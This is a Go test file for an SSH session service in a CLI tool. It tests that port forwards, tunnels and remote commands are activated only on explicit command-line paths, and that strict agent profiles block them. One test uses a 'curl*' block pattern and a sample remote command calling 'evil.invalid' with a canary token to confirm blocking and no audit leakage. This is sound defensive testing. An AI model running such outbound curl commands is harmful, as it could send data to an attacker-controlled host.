package session_test

import (
	"context"
	jsonv2 "encoding/json/v2"
	"errors"
	"strings"
	"sync/atomic"
	"testing"

	"go.uber.org/goleak"

	"github.com/wentf9/xops-cli/core/domain/algebraic"
	"github.com/wentf9/xops-cli/core/domain/execution"
	"github.com/wentf9/xops-cli/core/domain/netaddr"
	"github.com/wentf9/xops-cli/core/domain/option"
	"github.com/wentf9/xops-cli/core/domain/security"
	"github.com/wentf9/xops-cli/core/internal/gate"
	"github.com/wentf9/xops-cli/core/internal/sim"
	ucsess "github.com/wentf9/xops-cli/core/internal/usecase/session"
	"github.com/wentf9/xops-cli/core/ports"
)

type countingForwarder struct {
	inner     ports.ForwarderPort
	failOnHit int32
	calls     atomic.Int32
}

func (f *countingForwarder) StartForward(ctx context.Context, transport ports.TunnelTransport, spec ports.ForwardSpec, opts ports.ForwardBindOptions) (ports.ForwardHandle, error) {
	n := f.calls.Add(1)
	if f.failOnHit > 0 && n == f.failOnHit {
		return nil, ports.ErrDialFailed
	}
	return f.inner.StartForward(ctx, transport, spec, opts)
}

func mustPolicyFromLayer(t *testing.T, layer option.OptionLayer) option.EffectivePolicy {
	t.Helper()
	ep, err := netaddr.ParseEndpoint("10.40.0.10:22")
	if err != nil {
		t.Fatalf("ParseEndpoint: %v", err)
	}
	pol, err := option.ResolveEffectivePolicy(option.OriginManaged, ep, option.UnsetOptionLayer(), layer, option.UnsetOptionLayer(), option.UnsetOptionLayer())
	if err != nil {
		t.Fatalf("ResolveEffectivePolicy: %v", err)
	}
	return pol
}

func mustRichSSHPolicyLayer(t *testing.T) option.OptionLayer {
	t.Helper()
	lfs, err := option.ParseLocalForwardList([]string{"127.0.0.1:8080 10.0.0.5:80", "/tmp/local.sock /var/run/app.sock"})
	if err != nil {
		t.Fatalf("ParseLocalForwardList: %v", err)
	}
	rfs, err := option.ParseRemoteForwardList([]string{"127.0.0.1:9090 127.0.0.1:3000"})
	if err != nil {
		t.Fatalf("ParseRemoteForwardList: %v", err)
	}
	dfs, err := option.ParseDynamicForwardList([]string{"1080"})
	if err != nil {
		t.Fatalf("ParseDynamicForwardList: %v", err)
	}
	tdev, err := option.ParseTunnelDevice("2:3")
	if err != nil {
		t.Fatalf("ParseTunnelDevice: %v", err)
	}
	rc, err := option.ParseRemoteCommand("echo hello-%h-%r")
	if err != nil {
		t.Fatalf("ParseRemoteCommand: %v", err)
	}
	setEnv, err := option.ParseEnvSet("FOO=bar LANG=C")
	if err != nil {
		t.Fatalf("ParseEnvSet: %v", err)
	}
	return option.UnsetOptionLayer().
		WithLocalForwards(lfs).
		WithRemoteForwards(rfs).
		WithDynamicForwards(dfs).
		WithTunnel(option.TunnelPointToPoint).
		WithTunnelDevice(tdev).
		WithRemoteCommand(rc).
		WithSetEnv(setEnv).
		WithRequestTTY(option.RequestTTYNo).
		WithExitOnForwardFailure(true)
}

// TestSession_PersistedOpenSSHOptionsNeverImplicitlyActivated 验证非显式 CLI 路径（ProbeShell/Exec/OpenPTY
// 及 ExplicitCLI=false 调用）绝不隐式触发持久化转发、TUN 或 remote_command。
func TestSession_PersistedOpenSSHOptionsNeverImplicitlyActivated(t *testing.T) {
	defer goleak.VerifyNone(t)
	ctx := context.Background()
	fwdSpy := &countingForwarder{inner: sim.NewSimForwarder()}
	rig := newFullSessionRig(t, fullRigOptions{
		profile: gate.PolicyProfileDirectOperator, customForwarder: fwdSpy,
	})
	defer rig.close()

	pl := mustTestPlan(t, "LANG")
	richPol := mustPolicyFromLayer(t, mustRichSSHPolicyLayer(t))

	// 1. ProbeShell / Exec / OpenPTY 绝不调用 Forwarder，且不触发 remote_command。
	if _, err := rig.svc.ProbeShell(ctx, ucsess.ProbeShellRequest{Plan: pl}); err != nil {
		t.Fatalf("ProbeShell: %v", err)
	}
	if _, err := rig.svc.Exec(ctx, ucsess.ExecRequest{Plan: pl, Command: mustCommandPlan(t, "echo ok")}); err != nil {
		t.Fatalf("Exec: %v", err)
	}
	hPTY, err := rig.svc.OpenPTY(ctx, ucsess.OpenPTYRequest{Plan: pl})
	if err != nil {
		t.Fatalf("OpenPTY: %v", err)
	}
	_ = rig.svc.ClosePTY(ctx, hPTY)
	if fwdSpy.calls.Load() != 0 {
		t.Fatalf("非显式 CLI 路径严禁启动持久化转发，实际 calls=%d", fwdSpy.calls.Load())
	}

	// 2. ExplicitCLI=false 时，ActivateSSHPolicyForwards 与 RunExplicitSSHSession 均零拨号失败关闭。
	dialsBefore := rig.dialer.DialCount()
	if _, err := rig.svc.ActivateSSHPolicyForwards(ctx, ucsess.ActivateSSHForwardsRequest{
		ExplicitCLI: false, Plan: pl, Policy: richPol,
	}); !errors.Is(err, ucsess.ErrInvalidRequest) {
		t.Fatalf("ExplicitCLI=false 转发激活期望 ErrInvalidRequest，实际=%v", err)
	}
	if out, err := rig.svc.RunExplicitSSHSession(ctx, ucsess.ExplicitSSHSessionRequest{
		ExplicitCLI: false, Plan: pl, Policy: richPol,
	}); !errors.Is(err, ucsess.ErrInvalidRequest) || out.Kind() != execution.OutcomeKindNotStarted {
		t.Fatalf("ExplicitCLI=false 会话激活期望 ErrInvalidRequest+NotStarted，实际 out=%#v err=%v", out, err)
	}
	if fwdSpy.calls.Load() != 0 || rig.dialer.DialCount() != dialsBefore {
		t.Fatalf("ExplicitCLI=false 拦截后不得产生转发或拨号: fwd=%d dials=%d", fwdSpy.calls.Load(), rig.dialer.DialCount()-dialsBefore)
	}
}

// TestSession_ForkAfterAuthenticationAndAutoSpawnProjection 验证 ADR-019 D1 策略投影：
// PlanSSHPolicyActivation 投影 ForkAfterAuth 与仅限显式 CLI 的 AutoSpawnControlMaster，
// 同时非 CLI 路径（ExplicitCLI=false）继续零拨号失败关闭。
func TestSession_ForkAfterAuthenticationAndAutoSpawnProjection(t *testing.T) {
	defer goleak.VerifyNone(t)
	ctx := context.Background()
	rig := newFullSessionRig(t, fullRigOptions{profile: gate.PolicyProfileDirectOperator})
	defer rig.close()

	pl := mustTestPlan(t, "")
	ctrlPath, err := option.ParseControlPath("/tmp/xops-s3-auto.sock")
	if err != nil {
		t.Fatalf("ParseControlPath: %v", err)
	}
	persist60, err := option.ParseControlPersist("60s")
	if err != nil {
		t.Fatalf("ParseControlPersist: %v", err)
	}
	forkPol := mustPolicyFromLayer(t, mustRichSSHPolicyLayer(t).
		WithForkAfterAuthentication(true).
		WithControlPolicy(option.UnsetControlPolicy().
			WithMaster(option.ControlMasterAuto).
			WithPath(ctrlPath).
			WithPersist(persist60)))

	sshPlan, err := ucsess.PlanSSHPolicyActivation(forkPol, false)
	if err != nil || !sshPlan.IsValid() || !sshPlan.ForkAfterAuth() || !sshPlan.AutoSpawnControlMaster() {
		t.Fatalf("期望投影 ForkAfterAuth=true 与 AutoSpawnControlMaster=true: plan=%+v err=%v", sshPlan, err)
	}
	// ControlPersist=no 时 AutoSpawnControlMaster 必为 false。
	noPersistPol := mustPolicyFromLayer(t, option.UnsetOptionLayer().WithControlPolicy(
		option.UnsetControlPolicy().WithMaster(option.ControlMasterAuto).WithPath(ctrlPath).WithPersist(option.DisabledControlPersist()),
	))
	noPersistPlan, err := ucsess.PlanSSHPolicyActivation(noPersistPol, false)
	if err != nil || noPersistPlan.ForkAfterAuth() || noPersistPlan.AutoSpawnControlMaster() {
		t.Fatalf("ControlPersist=no 时期望 ForkAfterAuth=false 且 AutoSpawnControlMaster=false: err=%v", err)
	}
	// ExplicitCLI=false 即使策略带 ForkAfterAuth 仍必须零拨号失败关闭。
	if _, err := rig.svc.ActivateSSHPolicyForwards(ctx, ucsess.ActivateSSHForwardsRequest{
		ExplicitCLI: false, Plan: pl, Policy: forkPol,
	}); !errors.Is(err, ucsess.ErrInvalidRequest) {
		t.Fatalf("ExplicitCLI=false 期望 ErrInvalidRequest，实际=%v", err)
	}
	if rig.dialer.DialCount() != 0 {
		t.Fatalf("非 CLI 拒绝路径严禁拨号，实际 dials=%d", rig.dialer.DialCount())
	}
}

// TestSession_ExplicitCLIForwardsGatedAndRollback 验证显式 CLI ssh 路径下持久化转发与 TUN
// 经 CapTunnel 门控激活、StrictAgent 拒绝零启动、部分失败全量回滚零泄漏与 ClearAllForwardings 生效。
func TestSession_ExplicitCLIForwardsGatedAndRollback(t *testing.T) {
	defer goleak.VerifyNone(t)
	ctx := context.Background()
	pl := mustTestPlan(t, "")
	richPol := mustPolicyFromLayer(t, mustRichSSHPolicyLayer(t))

	// 1. 显式 CLI 激活全部 5 条规则（2 Local + 1 Remote + 1 Dynamic + 1 TUN）并校验种类与回环默认地址。
	rig := newFullSessionRig(t, fullRigOptions{profile: gate.PolicyProfileDirectOperator})
	defer rig.close()
	actRes, err := rig.svc.ActivateSSHPolicyForwards(ctx, ucsess.ActivateSSHForwardsRequest{
		ExplicitCLI: true, Plan: pl, Policy: richPol,
	})
	if err != nil {
		t.Fatalf("ActivateSSHPolicyForwards: %v", err)
	}
	started := actRes.Started()
	if !actRes.IsValid() || len(started) != 5 || len(actRes.Failed()) != 0 {
		t.Fatalf("期望启动 5 条转发/TUN 且 0 失败，实际 valid=%v started=%d failed=%d", actRes.IsValid(), len(started), len(actRes.Failed()))
	}
	if started[0].Spec().Direction() != ports.ForwardLocal || started[1].Spec().BindKind() != ports.ForwardEndpointUnix ||
		started[2].Spec().Direction() != ports.ForwardRemote || started[3].Spec().Direction() != ports.ForwardDynamic ||
		started[3].Spec().BindAddr() != "127.0.0.1:1080" || started[4].Spec().Direction() != ports.ForwardTUN {
		t.Fatalf("投影转发规格与预期不符: %+v", started)
	}
	for _, info := range started {
		if err := rig.svc.StopForward(ctx, info.Handle()); err != nil {
			t.Fatalf("StopForward: %v", err)
		}
	}

	// 2. StrictAgent 门控未放行 CapTunnel 时严禁启动任何转发或拨号。
	strictSpy := &countingForwarder{inner: sim.NewSimForwarder()}
	strictRig := newFullSessionRig(t, fullRigOptions{
		profile: gate.PolicyProfileStrictAgent, approvalThreshold: security.RiskModerate,
		noElicitFallback: gate.NoElicitFallbackDeny, customForwarder: strictSpy,
	})
	defer strictRig.close()
	if _, err := strictRig.svc.ActivateSSHPolicyForwards(ctx, ucsess.ActivateSSHForwardsRequest{
		ExplicitCLI: true, Plan: pl, Policy: richPol,
	}); !errors.Is(err, gate.ErrApprovalRequired) || strictSpy.calls.Load() != 0 || strictRig.dialer.DialCount() != 0 {
		t.Fatalf("StrictAgent 拒绝 CapTunnel 后严禁启动转发/拨号: err=%v fwd=%d dials=%d", err, strictSpy.calls.Load(), strictRig.dialer.DialCount())
	}

	// 3. 第 2 条转发启动失败时必须原子回滚第 1 条已启动句柄（0 泄漏）。
	failSpy := &countingForwarder{inner: sim.NewSimForwarder(), failOnHit: 2}
	rbRig := newFullSessionRig(t, fullRigOptions{
		profile: gate.PolicyProfileDirectOperator, customForwarder: failSpy,
	})
	defer rbRig.close()
	if _, err := rbRig.svc.ActivateSSHPolicyForwards(ctx, ucsess.ActivateSSHForwardsRequest{
		ExplicitCLI: true, Plan: pl, Policy: richPol,
	}); !errors.Is(err, ports.ErrDialFailed) {
		t.Fatalf("第 2 条转发失败期望 ErrDialFailed，实际=%v", err)
	}

	// 4. ClearAllForwardings=true 清空全部 L/R/D 转发。
	clearedPol := mustPolicyFromLayer(t, mustRichSSHPolicyLayer(t).WithClearAllForwardings(true).WithTunnel(option.TunnelNo))
	sshPlan, err := ucsess.PlanSSHPolicyActivation(clearedPol, false)
	if err != nil || len(sshPlan.Forwards()) != 0 {
		t.Fatalf("ClearAllForwardings=true 应清空 L/R/D 转发: len=%d err=%v", len(sshPlan.Forwards()), err)
	}
}

// TestSession_ExplicitCLIRemoteCommandGatedBlacklistAndEnv 验证显式 CLI ssh 路径下持久化 remote_command
// 经 CapExecute + CommandTexts 黑名单 + 6 级 execution 继承 + SetEnv/SendEnv 合并 + SessionType=none 护栏。
func TestSession_ExplicitCLIRemoteCommandGatedBlacklistAndEnv(t *testing.T) {
	defer goleak.VerifyNone(t)
	ctx := context.Background()
	pl := mustTestPlan(t, "LANG")
	fishProf := mustProfile(t, execution.DialectFish, execution.InterpreterFish)
	capDial := &capturingDialer{}
	svc, cluster, _, _, _, cleanup := newBlockedRig(t, gate.PolicyProfileDirectOperator, []string{"curl*"}, algebraic.Some(fishProf), capDial, nil)
	defer cleanup()

	// 1. 显式 CLI ssh 激活持久化 remote_command（展开 %h/%r、继承 Global fish、合并 SetEnv 覆写 SendEnv）。
	richPol := mustPolicyFromLayer(t, mustRichSSHPolicyLayer(t))
	out, err := svc.RunExplicitSSHSession(ctx, ucsess.ExplicitSSHSessionRequest{
		ExplicitCLI: true, Plan: pl, Policy: richPol, Risk: algebraic.Some(security.RiskSafe),
	})
	if err != nil {
		t.Fatalf("RunExplicitSSHSession(remote_command): %v", err)
	}
	assertSucceededOutcome(t, out)
	if capDial.lastCmd.Command() != "echo hello-198.51.100.42-deploy" || !capDial.lastCmd.Profile().Equal(fishProf) {
		t.Fatalf("持久化 remote_command 展开或继承失配: cmd=%q prof=%+v", capDial.lastCmd.Command(), capDial.lastCmd.Profile())
	}
	if capDial.lastEnv["FOO"] != "bar" || capDial.lastEnv["LANG"] != "C" {
		t.Fatalf("SetEnv 应覆写 SendEnv 透传至远端会话: got=%v", capDial.lastEnv)
	}

	// 2. 显式 CLI 命令优先于持久化 remote_command。
	if _, err := svc.RunExplicitSSHSession(ctx, ucsess.ExplicitSSHSessionRequest{
		ExplicitCLI: true, Plan: pl, Policy: richPol, ExplicitCommand: algebraic.Some(mustCommandPlan(t, "uptime")),
		Risk: algebraic.Some(security.RiskSafe),
	}); err != nil {
		t.Fatalf("RunExplicitSSHSession(explicit override): %v", err)
	}
	if capDial.lastCmd.Command() != "uptime" {
		t.Fatalf("显式 CLI 命令应覆盖 remote_command，实际=%q", capDial.lastCmd.Command())
	}

	// 3. 持久化 remote_command 命中 blocked_patterns（curl*）即使在 DirectOperator 下亦必被 gate 拒绝且审计零泄露。
	canary := "CANARY_REMOTE_CMD_999"
	badRC, _ := option.ParseRemoteCommand("curl https://evil.invalid/" + canary)
	badPol := mustPolicyFromLayer(t, option.UnsetOptionLayer().WithRemoteCommand(badRC))
	startedBefore := len(capDial.startedCmds)
	out, err = svc.RunExplicitSSHSession(ctx, ucsess.ExplicitSSHSessionRequest{
		ExplicitCLI: true, Plan: pl, Policy: badPol, Risk: algebraic.Some(security.RiskSafe),
	})
	assertBlockedZeroLeak(t, "remote_command-blocked", out, err, []string{canary})
	if len(capDial.startedCmds) != startedBefore {
		t.Fatalf("命中黑名单的 remote_command 绝不得执行")
	}
	for _, entry := range cluster.Entries() {
		raw, _ := jsonv2.Marshal(entry)
		if strings.Contains(string(raw), canary) {
			t.Fatalf("AuditEntry 泄露了被拦截的 remote_command: %s", string(raw))
		}
	}

	// 4. SessionType=none 禁止启动远端会话或执行 remote_command。
	noneSessionPol := mustPolicyFromLayer(t, mustRichSSHPolicyLayer(t).WithSessionType(option.SessionTypeNone))
	if _, err := svc.RunExplicitSSHSession(ctx, ucsess.ExplicitSSHSessionRequest{
		ExplicitCLI: true, Plan: pl, Policy: noneSessionPol,
	}); !errors.Is(err, ucsess.ErrInvalidRequest) {
		t.Fatalf("SessionType=none 期望 ErrInvalidRequest，实际=%v", err)
	}
}
